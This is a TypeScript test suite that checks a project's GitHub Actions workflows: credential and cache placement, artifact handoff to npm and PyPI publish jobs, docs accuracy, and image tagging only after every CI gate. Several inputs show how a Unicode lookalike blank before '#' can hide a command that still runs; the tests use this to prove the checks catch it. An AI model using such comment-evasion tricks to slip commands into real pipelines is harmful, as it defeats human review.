    // A deploy that is only named behind a '#' that may start a comment is not there; every line that the
    // shell may run as one is held to the flags.
    expect(deployLines(executableLinesConservative).length).toBeGreaterThan(0);
    for (const line of deployLines(executableLines)) {
      expect(line).toContain('-Dmaven.test.skip=true');
      expect(line).not.toContain('-DskipTests');
    }
  });

  it('finds a cache restored beside a publish credential', () => {
    const withSecret = (job: Record<string, unknown>): OidcWorkflow => ({ jobs: { publish: job } });
    const setupJava = {
      uses: 'actions/setup-java@v6',
      with: { cache: 'maven', 'gpg-private-key': '${{ secrets.GPG_KEY }}' },
    };
    expect(cachesBesideCredential(withSecret({ steps: [setupJava] }))).toEqual([
      'publish: actions/setup-java@v6 restores a cache',
    ]);
    // The credential may reach the job through its environment or a command line, not only a step input.
    const cacheOnly = { uses: 'actions/setup-node@v6', with: { cache: 'npm' } };
    expect(
      cachesBesideCredential(withSecret({ env: { TOKEN: '${{ secrets.NPM_TOKEN }}' }, steps: [cacheOnly] })),
    ).toEqual(['publish: actions/setup-node@v6 restores a cache']);
    expect(
      cachesBesideCredential(withSecret({ steps: [cacheOnly, { run: 'deploy --token ${{ secrets.DEPLOY_TOKEN }}' }] })),
    ).toEqual(['publish: actions/setup-node@v6 restores a cache']);
    // A job that holds nothing may restore one, and the run's own token is not a publish credential.
    expect(cachesBesideCredential(withSecret({ steps: [cacheOnly] }))).toEqual([]);
    expect(
      cachesBesideCredential(
        withSecret({ steps: [{ ...cacheOnly, env: { GH_TOKEN: '${{ secrets.GITHUB_TOKEN }}' } }] }),
      ),
    ).toEqual([]);
    expect(
      cachesBesideCredential({
        permissions: { 'id-token': 'write' },
        jobs: { publish: { steps: [{ uses: 'actions/cache@v4' }] } },
      }),
    ).toEqual(['publish: actions/cache@v4 restores a cache']);
  });
});

/**
 * A publish job checks nothing out: what it publishes is whatever its build job uploaded under the
 * artifact name it downloads, found where it downloads it. Neither job can see the other's text at run
 * time, so the pair has to agree here, before the first tag.
 *
 * upload-artifact stores a single glob under the directory that holds it, so the tarball carries no
 * directory part; download-artifact by name extracts into the given path itself. `if-no-files-found:
 * error` stops a build that packed nothing, and the pinned npm refuses both a glob that matched nothing
 * (ENOENT) and a second tarball (a usage error for two arguments), so the publish takes exactly one
 * file or fails.
 */
describe('a publish job takes the artifact its build job uploads', () => {
  type FlowStep = Omit<Step, 'with'> & { with?: Record<string, string>; 'working-directory'?: string };
  type FlowJob = {
    needs?: string | string[];
    defaults?: { run?: { 'working-directory'?: string } };
    steps?: FlowStep[];
  };
  const jobsOf = (file: string): Record<string, FlowJob> =>
    (workflowOf(file) as unknown as { jobs: Record<string, FlowJob> }).jobs;
  const only = (job: FlowJob, action: string): FlowStep => {
    const found = (job.steps ?? []).filter(step => (step.uses ?? '').startsWith(`${action}@`));
    expect(found).toHaveLength(1);
    return found[0];
  };
  const indexOfUses = (job: FlowJob, action: string): number =>
    (job.steps ?? []).findIndex(step => (step.uses ?? '').startsWith(`${action}@`));
  const dirOf = (target: string | undefined): string => (target ?? '').replace(/\/+$/, '');
  // Read exactly: the first publish line the shell may run is the one that has to name the artifact.
  const runsOf = (job: FlowJob): string => (job.steps ?? []).map(step => executableLines(step.run ?? '')).join('\n');

  it('js-sdk-release.yml: the tarball npm pack writes is the one the publish step names', () => {
    const { build, publish } = jobsOf('js-sdk-release.yml');
    const upload = only(build, 'actions/upload-artifact');
    const download = only(publish, 'actions/download-artifact');
    // `npm pack` writes into the working directory of its step, and the upload names that directory's
    // tarballs: one pattern, one level, so one search path and no directory in the stored name.
    const pack = (build.steps ?? []).findIndex(step => /^npm pack$/m.test(executableLines(step.run ?? '')));
    expect(pack).toBeGreaterThan(-1);
    expect(pack).toBeLessThan((build.steps ?? []).indexOf(upload));
    expect((build.steps ?? [])[pack]['working-directory']).toBeUndefined();
    expect(upload.with?.path).toBe(`${build.defaults?.run?.['working-directory']}/*.tgz`);
    expect(upload.with?.['if-no-files-found']).toBe('error');
    // The two jobs agree on the artifact and on where it lands, and the download runs first.
    expect(download.with?.name).toBe(upload.with?.name);
    expect([publish.needs ?? []].flat()).toContain('build');
    const target = /^npm publish\s+(?:-\S+\s+)*(\S+)/m.exec(runsOf(publish))?.[1];
    expect(target).toBe(
      `"$GITHUB_WORKSPACE"/${dirOf(download.with?.path)}/${path.posix.basename(upload.with?.path ?? '')}`,
    );
    const publishAt = (publish.steps ?? []).findIndex(step => /^npm publish\b/m.test(executableLines(step.run ?? '')));
    expect(indexOfUses(publish, 'actions/download-artifact')).toBeLessThan(publishAt);
  });

  it('python-sdk-release.yml: the files python -m build writes are the ones the publish step uploads', () => {
    const { build, publish } = jobsOf('python-sdk-release.yml');
    const upload = only(build, 'actions/upload-artifact');
    const download = only(publish, 'actions/download-artifact');
    const pypi = only(publish, 'pypa/gh-action-pypi-publish');
    // `python -m build` writes dist/ under the working directory of its step.
    const built = (build.steps ?? []).find(step => /^python -m build$/m.test(executableLines(step.run ?? '')));
    expect(built?.['working-directory']).toBeDefined();
    expect(dirOf(upload.with?.path)).toBe(`${built?.['working-directory']}/dist`);
    expect(upload.with?.['if-no-files-found']).toBe('error');
    // The same artifact and the same directory in the three places, and the download runs first.
    expect(download.with?.name).toBe(upload.with?.name);
    expect(dirOf(download.with?.path)).toBe(dirOf(upload.with?.path));
    expect(dirOf(pypi.with?.['packages-dir'])).toBe(dirOf(download.with?.path));
    expect([publish.needs ?? []].flat()).toContain('build');
    expect(indexOfUses(publish, 'actions/download-artifact')).toBeLessThan(
      indexOfUses(publish, 'pypa/gh-action-pypi-publish'),
    );
  });
});

/**
 * The operator-facing text around the entrypoint, the probes and the backup scripts states what they
 * do. Each of these was once true of an earlier version and outlived the change that made it false.
 */
describe('deployment docs describe what the entrypoint, probes and backup scripts do', () => {
  const root = path.join(__dirname, '..', '..');
  const read = (file: string): string => fs.readFileSync(path.join(root, file), 'utf8');

  // A non-root start leaves before the re-own, so there a host chown is the fix, not a no-op.
  it('scopes "a host chown is not a fix" to the root start', () => {
    const bullet = read('docs/12-troubleshooting-faq.md')
      .split('\n')
      .find(line => line.includes('of the host directory is not a fix'));
    expect(bullet).toMatch(/root start/);
  });

  // A non-root start never re-owns what the restore writes, and a root helper pod is refused in a
  // namespace enforcing Pod Security "restricted". The helper runs as the app user, so both hold.
  it('runs the Helm restore helper as the app user, and scopes the compose re-own to the root start', () => {
    const doc = read('docs/11-operational-runbooks.md');
    const helper = doc.slice(
      doc.indexOf('  name: openwa-restore'),
      doc.indexOf('> EOF', doc.indexOf('  name: openwa-restore')),
    );
    expect(helper).toMatch(/runAsNonRoot: true/);
    expect(helper).toMatch(/runAsUser: 997/);
    expect(helper).toMatch(/fsGroup: 997/);
    expect(helper).toMatch(/seccompProfile: \{ type: RuntimeDefault \}/);
    expect(helper).toMatch(/allowPrivilegeEscalation: false/);
    expect(helper).toMatch(/capabilities: \{ drop: \[ALL\] \}/);
    const handBack = doc
      .replace(/\n> # /g, ' ')
      .split(/[.;] /)
      .find(sentence => sentence.includes('hands the restored files back'));
    expect(handBack).toMatch(/root start/);
  });

  // Session auto-start is detached: boot does not wait for it, so no probe covers it.
  it('does not claim the startupProbe covers session restore', () => {
    expect(read('docs/13-horizontal-scaling.md')).not.toMatch(/off during boot \([^)]*session/);
    expect(read('scripts/check-chart-behaviour.mjs')).not.toMatch(/sessions to restore/);
  });

  // A checkout with CRLF endings has them in values.yaml too, and the setups documented there are found by their lines.
  it('reads the setups values.yaml documents on a checkout with CRLF endings', () => {
    const reads = read('scripts/check-chart-behaviour.mjs').match(/readFileSync\(`[^`]*values\.yaml`.*/g) ?? [];
    expect(reads.length).toBeGreaterThan(0);
    expect(reads.filter(line => !line.includes(String.raw`.replace(/\r\n/g, '\n')`))).toEqual([]);
  });

  // The chart's liveness budget lives in statefulset.yaml; a copied figure goes stale.
  it('does not restate the chart liveness budget in session comments', () => {
    for (const file of ['src/modules/session/session.service.ts', 'src/modules/session/session.service.spec.ts']) {
      expect(read(file)).not.toMatch(/the chart's (?:budget )?is ~\d+s/);
    }
  });

  // The startupProbe suspends liveness until it first succeeds, so a closed port at boot meets it, not liveness.
  it('names the startupProbe as the budget a closed port at boot runs against', () => {
    for (const file of ['src/modules/session/session.service.ts', 'src/modules/session/session.service.spec.ts']) {
      const text = read(file).replace(/\n\s*\/\/ ?/g, ' ');
      expect(text).not.toMatch(/every liveness\s+probe/i);
      expect(text).not.toMatch(/the chart's liveness budget/);
      expect(text).toMatch(/the chart's startupProbe budget/);
    }
  });

  // The note is written for any archive holding engine state, including one taken with sessions stopped.
  it('words the ENGINE-STATE-NOTE as a possibility in the restore.sh header', () => {
    const phrase = 'ENGINE-STATE-NOTE (engine auth state that may have been copied while the app ran)';
    const header = read('scripts/restore.sh')
      .split('\n')
      .filter(line => line.startsWith('#'))
      .map(line => line.replace(/^#\s*/, ''))
      .join(' ');
    expect(header).toContain(phrase);
    expect(read('docs/11-operational-runbooks.md')).toContain(phrase);
  });
});

/**
 * `ghcr.io/<repo>:main` is the channel an operator pulls to track main. Two things once decided which
 * commit it pointed at: whichever push run finished its build last, even an older commit's, and a push
 * that happened before the non-root smoke test, so an image that failed the smoke had already moved it.
 * The image build now starts with the gates instead of behind them, so what it pushes must carry no name:
 * each architecture goes up by digest, and the `publish` job names the pair only after every gate and both
 * builds, the smoke tests included, have passed. The branch tag moves in that job's last step, and only
 * while the commit is still the branch head.
 */
describe('ci.yml names the image only after every gate, and moves the branch tag only at the tested head', () => {
  type CiStep = Step & { if?: string; id?: string; 'continue-on-error'?: unknown };
  type CiJob = {
    'runs-on'?: string;
    needs?: string | string[];
    if?: string;
    'continue-on-error'?: unknown;
    strategy?: { 'fail-fast'?: boolean; matrix?: Record<string, unknown> };
    steps?: CiStep[];
  };
  type CiWorkflow = {
    concurrency?: { group?: string; 'cancel-in-progress'?: boolean | string; queue?: string };
    jobs?: Record<string, CiJob>;
  };
  const ci = (): CiWorkflow => workflowOf('ci.yml');
  const dockerSteps = (): CiStep[] => ci().jobs?.docker?.steps ?? [];
  const publishSteps = (): CiStep[] => ci().jobs?.publish?.steps ?? [];
  const copyOf = <T>(value: T): T => JSON.parse(JSON.stringify(value)) as T;

  it('finds the docker and publish jobs and their steps', () => {
    expect(dockerSteps().length).toBeGreaterThan(5);
    expect(publishSteps().length).toBeGreaterThan(3);
  });

  // One group per pull request, so a new push cancels the superseded run; one group per push run
  // (run_id), so pushes to main are never queued behind, or cancelled by, each other.
  it('cancels superseded pull request runs without grouping push runs together', () => {
    const concurrency = ci().concurrency;
    expect(concurrency?.['cancel-in-progress']).toBe(true);
    expect(concurrency?.group).toContain('github.event.pull_request.number');
    expect(concurrency?.group).toContain('github.run_id');
    // github.ref would put every push to main in one group, where a third push cancels the pending
    // run of the second and that commit never gets tests or an image.
    expect(concurrency?.group).not.toMatch(/github\.ref\b/);
  });

  // The tag rule of each job: the build job keeps one for its version label and one for validating
  // the release semver tag rules, and `publish` keeps one for the SHA tag it applies. None may carry
  // the branch tag, which comes from the head check and nowhere else.
  it('never takes the branch tag from a tag rule', () => {
    const tagRules = [...dockerSteps(), ...publishSteps()]
      .filter(step => (step.uses ?? '').startsWith('docker/metadata-action'))
      .map(step => String((step.with as { tags?: string } | undefined)?.tags ?? ''));
    expect(tagRules.length).toBe(3);
    expect(executableLines(tagRules.join('\n'))).not.toContain('type=ref,event=branch');
  });

  it('derives the lowercase GHCR image name directly from github.repository and exercises release semver metadata rules', () => {
    const nameStep = dockerSteps().find(step => step.id === 'image');
    expect(nameStep).toBeDefined();
    expect((nameStep?.env as Record<string, string> | undefined)?.REPO).toBe('${{ github.repository }}');
    expect((nameStep?.env as Record<string, string> | undefined)?.TAG).toBeUndefined();
    expect(executableLinesConservative(nameStep?.run ?? '')).toBe('echo "name=ghcr.io/${REPO,,}" >> "$GITHUB_OUTPUT"');

    const releaseMeta = dockerSteps().find(step => step.id === 'release_meta');
    expect(releaseMeta?.uses).toMatch(/^docker\/metadata-action@[0-9a-f]{40}$/);
    const releaseTagsInput = String((releaseMeta?.with as { tags?: string } | undefined)?.tags ?? '');
    expect(releaseTagsInput).toContain('type=semver,pattern={{version}},value=');
    expect(releaseTagsInput).toContain('type=semver,pattern={{major}}.{{minor}},value=');

    const publishTagStep = publishSteps()[publishSteps().length - 1];
    expect((publishTagStep?.env as Record<string, string> | undefined)?.REPO).toBe('${{ github.repository }}');
    expect(executableLinesConservative(publishTagStep?.run ?? '')).toContain('image="ghcr.io/${REPO,,}"');
    expect(executableLinesConservative(publishTagStep?.run ?? '')).not.toContain('${SHA_TAG%:*}');
  });

  // What is wrong with the image build job. Nothing in it may give the image a name: no step that MAY run
  // `imagetools create` (the exact reading, so a tagging written as `echo x<U+00A0>#; docker buildx
  // imagetools create ...` is seen), no build that sets `push` or tags the image with anything but the local
  // smoke tag, and exactly one build that pushes, by digest and for pushes only.
  const dockerProblems = (steps: CiStep[]): string[] => {
    const found: string[] = [];
    if (steps.some(step => executableLines(step.run ?? '').includes('imagetools create'))) {
      found.push('a docker step may tag the image');
    }
    const builds = steps
      .filter(step => (step.uses ?? '').startsWith('docker/build-push-action'))
      .map(step => (step.with ?? {}) as Record<string, string | boolean | undefined>);
    for (const input of builds) {
      if (input.push !== undefined) found.push('a build step sets push');
      if (input.platforms !== undefined && input.platforms !== 'linux/${{ matrix.arch }}') {
        found.push(`a build step builds ${String(input.platforms)}`);
      }
      if (input.tags !== undefined && !String(input.tags).startsWith('openwa-ci:')) {
        found.push(`a build step tags ${String(input.tags)}`);
      }
      if (input.outputs !== undefined) {
        const outputs = String(input.outputs);
        if (!outputs.includes('push-by-digest=true')) found.push('a build step pushes by name');
        if (!outputs.includes('name-canonical=true')) found.push('a build step names the pushed image');
        if (!outputs.includes("github.event_name == 'push'")) found.push('a build step pushes on pull requests');
      }
    }
    if (builds.filter(input => input.outputs !== undefined).length !== 1) found.push('not one build step pushes');
    return found;
  };

  // The smoke tests run on both legs, each against the image it loads for its own architecture: the arm64
  // image's browser is Debian's chromium and the amd64 one is Chrome for Testing, so a pass on one leg says
  // nothing about the other. The one step that loads the image and every step that certainly runs one of the
  // scripts carry no condition, and the load reads the cache scope its own leg's build writes.
  const SMOKE_SCRIPTS = ['smoke-test-non-root.sh', 'smoke-test-engine-libs.sh'];
  const smokeProblems = (steps: CiStep[]): string[] => {
    const inputs = (step: CiStep | undefined): Record<string, unknown> => (step?.with ?? {}) as Record<string, unknown>;
    const buildCache = inputs(steps.find(step => 'outputs' in inputs(step)))['cache-from'];
    const loads = steps.flatMap((step, i) => (inputs(step).load === true ? [i] : []));
    const found = loads.length === 1 ? [] : ['not one step loads the smoke image'];
    for (const i of loads) {
      if (steps[i].if !== undefined) found.push(`step ${i + 1} loads the smoke image only for ${steps[i].if}`);
      const cache = inputs(steps[i])['cache-from'];
      if (cache !== buildCache) found.push(`step ${i + 1} reads the cache ${String(cache)}`);
    }
    const reads = steps.map(step => executableLinesConservative(step.run ?? ''));
    return [
      ...found,
      ...SMOKE_SCRIPTS.flatMap(script => {
        const at = reads.flatMap((run, i) => (run.includes(script) ? [i] : []));
        if (at.length === 0) return [`no step runs ${script}`];
        return at
          .filter(i => steps[i].if !== undefined)
          .map(i => `step ${i + 1} runs ${script} only for ${steps[i].if}`);
      }),
    ];
  };

  // Each architecture builds on a runner of its own kind. The expression is compared whole, so that no label
  // can be swapped for a machine that outlives the job, which holds the registry token, and the matrix is
  // exactly the two architectures: an `include` or an `exclude` would change what is built.
  const RUNS_ON = "${{ matrix.arch == 'arm64' && 'ubuntu-24.04-arm' || 'ubuntu-latest' }}";
  const legProblems = (job: CiJob | undefined): string[] => {
    const found: string[] = [];
    if (job?.['runs-on'] !== RUNS_ON) found.push(`runs-on ${String(job?.['runs-on'])}`);
    if (JSON.stringify(job?.strategy?.matrix) !== JSON.stringify({ arch: ['amd64', 'arm64'] })) {
      found.push('the matrix is not amd64 and arm64');
    }
    return found;
  };

  // What is wrong with the steps of the publish job. Two readings, because the two halves are different
  // questions: every step the shell MAY run `imagetools create` in has to be the last one (exact), or a tagging
  // written as `echo x<U+00A0>#; docker buildx imagetools create ...` runs ahead of the head check while this
  // reads green, and the last step has to be one that CERTAINLY runs it (conservative). That step tags the
  // SHA first, then checks the index and the branch head, and only its last call gives the branch tag.
  const publishStepProblems = (steps: CiStep[]): string[] => {
    const last = steps.length - 1;
    const found: string[] = [];
    // Last, so every step added to this job gates the tagging.
    steps.forEach((step, i) => {
      if (i !== last && executableLines(step.run ?? '').includes('imagetools create')) {
        found.push(`step ${i + 1} may tag the image, before the end`);
      }
    });
    const run = executableLinesConservative(steps[last]?.run ?? '');
    // Each call sits on one line, so the line from its start says what it does.
    const calls: Array<{ at: number; text: string }> = [];
    for (let at = run.indexOf('imagetools create'); at !== -1; at = run.indexOf('imagetools create', at + 1)) {
      const end = run.indexOf('\n', at);
      calls.push({ at, text: run.slice(at, end === -1 ? undefined : end) });
    }
    if (calls.length === 0) return [...found, 'the last step does not tag the image'];
    const dryRuns = calls.filter(call => call.text.includes('--dry-run'));
    const taggings = calls.filter(call => call.text.includes('--tag') && !call.text.includes('--dry-run'));
    const check = run.indexOf('amd64,arm64');
    const lookup = run.indexOf('git ls-remote');
    if (taggings.length !== 2) {
      found.push('the SHA tag and the branch tag are not given by a call each');
    } else {
      const [named, branch] = taggings;
      // Nothing is named until the index has been built and read: `:<sha>` is for an image that lists both.
      if (dryRuns.length !== 1 || dryRuns[0].at > named.at) {
        found.push('the index is not built without a name before it is named');
      } else if (check < dryRuns[0].at || check > named.at) {
        found.push('the index is not checked for both architectures before it is named');
      }
      // The call that names the image first gives the SHA tag and nothing else, whatever else its line carries.
      if (named.text.includes('GITHUB_REF_NAME')) found.push('the SHA tagging gives the branch tag');
      if (lookup === -1) found.push('the tagging does not look up the branch head');
      else if (lookup > branch.at) found.push('the branch head is looked up after the branch tagging');
    }
    if (!/GITHUB_SHA/.test(run)) found.push('the tagging does not compare the commit');
    return found;
  };

  // Every gate before it, and pushes only. The condition is compared whole: `always() && ...` would run the
  // job past a failed gate.
  const publishJobProblems = (job: CiJob | undefined): string[] => {
    const needs = ([] as string[]).concat(job?.needs ?? []);
    const found = ['build', 'test-postgres', 'docker']
      .filter(gate => !needs.includes(gate))
      .map(gate => `publish does not wait for ${gate}`);
    if (job?.if !== "github.event_name == 'push'") found.push('publish does not run for pushes only');
    return found;
  };

  it('builds each architecture on a runner of its own kind, and names nothing', () => {
    expect(legProblems(ci().jobs?.docker)).toEqual([]);
    expect(dockerProblems(dockerSteps())).toEqual([]);
  });

  it('runs both smoke tests on each leg, against the image that leg loads', () => {
    expect(smokeProblems(dockerSteps())).toEqual([]);
  });

  it('tags the image in the last step of a job that waits for every gate, for pushes only', () => {
    expect(publishJobProblems(ci().jobs?.publish)).toEqual([]);
    expect(publishStepProblems(publishSteps())).toEqual([]);
  });

  const TAGGING = 'docker buildx imagetools create --tag ghcr.io/x/openwa:${GITHUB_REF_NAME} ghcr.io/x/openwa:abc1234';

  // The same checks on copies of the jobs as they ship, each edited the way a change would be.
  it('refuses a publish job that tags early, only names the tagging behind a #, or stops waiting', () => {
    const early = (run: string): CiStep[] => {
      const steps = copyOf(publishSteps());
      steps.splice(steps.length - 1, 0, { run });
      return steps;
    };
    // Each blank the shell reads as part of a word, and the line separator of YAML 1.1: the `#` after one is no
    // comment, so the tagging after the `;` is a command that runs before the head check.
    for (const blank of [...BLANK_LOOKALIKES, String.fromCharCode(0x2028)]) {
      const code = `U+${blank.charCodeAt(0).toString(16)}`;
      expect([code, publishStepProblems(early(`echo x${blank}#; ${TAGGING}`))]).toEqual([
        code,
        [`step ${publishSteps().length} may tag the image, before the end`],
      ]);
    }
    // The same line behind a space is a comment: nothing runs, so the job is as it ships.
    expect(publishStepProblems(early(`echo x # ${TAGGING}`))).toEqual([]);
    // Only the exact reading finds a tagging that is named and not run, so the last step must run it.
    const mention = copyOf(publishSteps());
    mention[mention.length - 1].run = `echo x${BLANK_LOOKALIKES[0]}# ${TAGGING}\ngit ls-remote\n$GITHUB_SHA`;
    expect(publishStepProblems(mention)).toEqual(['the last step does not tag the image']);
    // A step after the tagging.
    const appended = copyOf(publishSteps());
    appended.push({ run: 'echo done' });
    expect(publishStepProblems(appended)).toEqual([
      `step ${appended.length - 1} may tag the image, before the end`,
      'the last step does not tag the image',
    ]);
    // The last step as a sequence of commands: the index built without a name and checked, the SHA tag, the
    // head lookup, the branch tag.
    const DRY_RUN = 'archs="$(docker buildx imagetools create --dry-run a b | jq -r x)"';
    const CHECK = '[ "$archs" = "amd64,arm64" ] || exit 1';
    const SHA_TAGGING = 'docker buildx imagetools create --tag a b c';
    const LOOKUP = 'git ls-remote origin x';
    const lastStep = (...lines: string[]): CiStep[] => {
      const steps = copyOf(publishSteps());
      steps[steps.length - 1].run = [...lines, 'echo $GITHUB_SHA'].join('\n');
      return steps;
    };
    const problemsOf = (...lines: string[]): string[] => publishStepProblems(lastStep(...lines));
    expect(problemsOf(DRY_RUN, CHECK, SHA_TAGGING, LOOKUP, TAGGING)).toEqual([]);
    // The index is checked after it is named, before it is built, or not at all; or never built without a name.
    const UNCHECKED = 'the index is not checked for both architectures before it is named';
    const UNBUILT = 'the index is not built without a name before it is named';
    expect(problemsOf(DRY_RUN, SHA_TAGGING, CHECK, LOOKUP, TAGGING)).toEqual([UNCHECKED]);
    expect(problemsOf(CHECK, DRY_RUN, SHA_TAGGING, LOOKUP, TAGGING)).toEqual([UNCHECKED]);
    expect(problemsOf(DRY_RUN, SHA_TAGGING, LOOKUP, TAGGING)).toEqual([UNCHECKED]);
    expect(problemsOf(CHECK, SHA_TAGGING, LOOKUP, TAGGING)).toEqual([UNBUILT]);
    expect(problemsOf(SHA_TAGGING, DRY_RUN, CHECK, LOOKUP, TAGGING)).toEqual([UNBUILT]);
    // A head check that comes after the branch tag, or never comes.
    expect(problemsOf(DRY_RUN, CHECK, SHA_TAGGING, TAGGING, LOOKUP)).toEqual([
      'the branch head is looked up after the branch tagging',
    ]);
    expect(problemsOf(DRY_RUN, CHECK, SHA_TAGGING, TAGGING)).toEqual(['the tagging does not look up the branch head']);
    // The branch tag given with the SHA tag, ahead of the head check.
    const EARLY_BRANCH_TAG = 'docker buildx imagetools create --tag a --tag x:${GITHUB_REF_NAME} b c';
    expect(problemsOf(DRY_RUN, CHECK, EARLY_BRANCH_TAG, LOOKUP, TAGGING)).toEqual([
      'the SHA tagging gives the branch tag',
    ]);
    // One call that gives both names, or a third name.
    const SPLIT = 'the SHA tag and the branch tag are not given by a call each';
    expect(problemsOf(DRY_RUN, CHECK, EARLY_BRANCH_TAG, LOOKUP)).toEqual([SPLIT]);
    expect(
      problemsOf(DRY_RUN, CHECK, SHA_TAGGING, LOOKUP, TAGGING, 'docker buildx imagetools create --tag l a'),
    ).toEqual([SPLIT]);
    // A tagging that is only a dry run is no tagging, and the branch head has to be compared with the commit.
    expect(
      problemsOf(DRY_RUN, CHECK, 'docker buildx imagetools create --dry-run --tag a b c', LOOKUP, TAGGING),
    ).toEqual([SPLIT]);
    const uncompared = lastStep(DRY_RUN, CHECK, SHA_TAGGING, LOOKUP, TAGGING);
    uncompared[uncompared.length - 1].run = (uncompared[uncompared.length - 1].run ?? '').replace('$GITHUB_SHA', '');
    expect(publishStepProblems(uncompared)).toEqual(['the tagging does not compare the commit']);
    // A job that stops waiting for a gate, or runs past a failed one.
    for (const gate of ['build', 'test-postgres', 'docker']) {
      const job = copyOf(ci().jobs?.publish) as CiJob;
      job.needs = ([] as string[]).concat(job.needs ?? []).filter(need => need !== gate);
      expect(publishJobProblems(job)).toEqual([`publish does not wait for ${gate}`]);
    }
    for (const condition of [
      "always() && github.event_name == 'push'",
      "github.event_name != 'pull_request'",
      undefined,
    ]) {
      const job = copyOf(ci().jobs?.publish) as CiJob;
      job.if = condition;
      expect(publishJobProblems(job)).toEqual(['publish does not run for pushes only']);
    }
  });

  it('refuses a docker job that names the image, loses a leg or skips a smoke test', () => {
    const edited = (edit: (steps: CiStep[]) => void): CiStep[] => {
      const steps = copyOf(dockerSteps());
      edit(steps);
      return steps;
    };
    const inputs = (step: CiStep | undefined): Record<string, unknown> => (step?.with ?? {}) as Record<string, unknown>;
    const pusher = (steps: CiStep[]): CiStep | undefined => steps.find(step => 'outputs' in inputs(step));
    const smokeAt = (steps: CiStep[], script: string): number =>
      steps.findIndex(step => (step.run ?? '').includes(script));

    // A step that tags: behind each blank the shell reads as part of a word the `#` is no comment, behind a
    // space it is one and nothing runs.
    for (const blank of [...BLANK_LOOKALIKES, String.fromCharCode(0x2028)]) {
      const code = `U+${blank.charCodeAt(0).toString(16)}`;
      const steps = edited(all => all.push({ run: `echo x${blank}#; ${TAGGING}` }));
      expect([code, dockerProblems(steps)]).toEqual([code, ['a docker step may tag the image']]);
    }
    expect(dockerProblems(edited(all => all.push({ run: `echo x # ${TAGGING}` })))).toEqual([]);
    // A build that names the image, or pushes by a name, or on a pull request.
    expect(dockerProblems(edited(all => (inputs(pusher(all)).push = true)))).toEqual(['a build step sets push']);
    expect(dockerProblems(edited(all => (inputs(pusher(all)).tags = 'ghcr.io/x/openwa:main')))).toEqual([
      'a build step tags ghcr.io/x/openwa:main',
    ]);
    expect(
      dockerProblems(edited(all => (inputs(pusher(all)).outputs = 'type=image,name=ghcr.io/x/openwa,push=true'))),
    ).toEqual([
      'a build step pushes by name',
      'a build step names the pushed image',
      'a build step pushes on pull requests',
    ]);
    expect(dockerProblems(edited(all => delete inputs(pusher(all)).outputs))).toEqual(['not one build step pushes']);
    // A smoke test that skips a leg, or is only named behind a `#`.
    for (const script of SMOKE_SCRIPTS) {
      const at = smokeAt(dockerSteps(), script);
      for (const arch of ['amd64', 'arm64']) {
        expect(smokeProblems(edited(all => (all[at].if = `matrix.arch == '${arch}'`)))).toEqual([
          `step ${at + 1} runs ${script} only for matrix.arch == '${arch}'`,
        ]);
      }
      expect(smokeProblems(edited(all => (all[at].run = `echo x${BLANK_LOOKALIKES[0]}# ./scripts/${script}`)))).toEqual(
        [`no step runs ${script}`],
      );
    }
    // An image loaded for one leg only, from the other leg's cache, or not at all.
    const loadAt = dockerSteps().findIndex(step => inputs(step).load === true);
    expect(smokeProblems(edited(all => (all[loadAt].if = "matrix.arch == 'amd64'")))).toEqual([
      `step ${loadAt + 1} loads the smoke image only for matrix.arch == 'amd64'`,
    ]);
    expect(smokeProblems(edited(all => (inputs(all[loadAt])['cache-from'] = 'type=gha,scope=docker-amd64')))).toEqual([
      `step ${loadAt + 1} reads the cache type=gha,scope=docker-amd64`,
    ]);
    expect(smokeProblems(edited(all => delete inputs(all[loadAt]).load))).toEqual([
      'not one step loads the smoke image',
    ]);
    // A build for a platform the leg is not on.
    expect(
      dockerProblems(
        edited(all => (inputs(all.find(step => 'platforms' in inputs(step)))['platforms'] = 'linux/arm64')),
      ),
    ).toEqual(['a build step builds linux/arm64']);
    // A job that loses a leg, adds one through `include`, or builds on a machine of another name.
    const MATRIX_PROBLEM = 'the matrix is not amd64 and arm64';
    const withMatrix = (matrix: Record<string, unknown>): CiJob => {
      const job = copyOf(ci().jobs?.docker) as CiJob;
      job.strategy = { ...job.strategy, matrix };
      return job;
    };
    expect(legProblems(withMatrix({ arch: ['amd64'] }))).toEqual([MATRIX_PROBLEM]);
    expect(legProblems(withMatrix({ arch: ['amd64', 'arm64'], include: [{ arch: 'riscv64' }] }))).toEqual([
      MATRIX_PROBLEM,
    ]);
    const selfHosted = copyOf(ci().jobs?.docker) as CiJob;
    selfHosted['runs-on'] = "${{ matrix.arch == 'arm64' && 'self-hosted' || 'ubuntu-latest' }}";
    expect(legProblems(selfHosted)).toEqual([`runs-on ${String(selfHosted['runs-on'])}`]);
    const fixed = copyOf(ci().jobs?.docker) as CiJob;
    fixed['runs-on'] = 'ubuntu-latest';
    expect(legProblems(fixed)).toEqual(['runs-on ubuntu-latest']);
  });

  // A job or step that may fail without failing the run counts as passed for the jobs that wait for it: a
  // gate that broke, an image build that broke or a smoke test that ran nothing would still let the tagging
  // go ahead. Any value counts, `false` included, so that turning it on later is a change made here.
  const softenedOf = (jobs: Record<string, CiJob> | undefined): string[] =>
    Object.entries(jobs ?? {}).flatMap(([name, job]) => [
      ...(job['continue-on-error'] !== undefined ? [`${name}: job`] : []),
      ...(job.steps ?? []).flatMap((step, i) =>
        step['continue-on-error'] !== undefined ? [`${name}: step ${i + 1}`] : [],
      ),
    ]);

  it('lets no job or step fail without failing the run', () => {
    expect(softenedOf(ci().jobs)).toEqual([]);
    const jobs = copyOf(ci().jobs) as Record<string, CiJob>;
    jobs.docker['continue-on-error'] = true;
    (jobs.publish.steps ?? [])[0]['continue-on-error'] = '${{ true }}';
    (jobs.test.steps ?? [])[1]['continue-on-error'] = false;
    expect(softenedOf(jobs)).toEqual(['test: step 2', 'docker: job', 'publish: step 1']);
  });

  // The release build runs both architectures natively on matching runners (no QEMU) and reads each
  // architecture's cache from the scope ci.yml's matching leg writes on main, without exporting a
  // cache of its own.
  it('reads the release build cache from the scopes the CI legs write, writes none, and builds natively', () => {
    const buildInputs = (steps: Step[] | undefined): Record<string, unknown>[] =>
      (steps ?? [])
        .filter(step => (step.uses ?? '').startsWith('docker/build-push-action'))
        .map(step => (step.with ?? {}) as Record<string, unknown>);
    const releaseWorkflow = workflowOf('release.yml') as CiWorkflow;
    const releaseBuildJob = releaseWorkflow.jobs?.['docker-build'];
    expect(legProblems(releaseBuildJob)).toEqual([]);
    const releaseUsesQemu = Object.values(releaseWorkflow.jobs ?? {})
      .flatMap(job => job.steps ?? [])
      .some(step => (step.uses ?? '').startsWith('docker/setup-qemu-action'));
    expect(releaseUsesQemu).toBe(false);
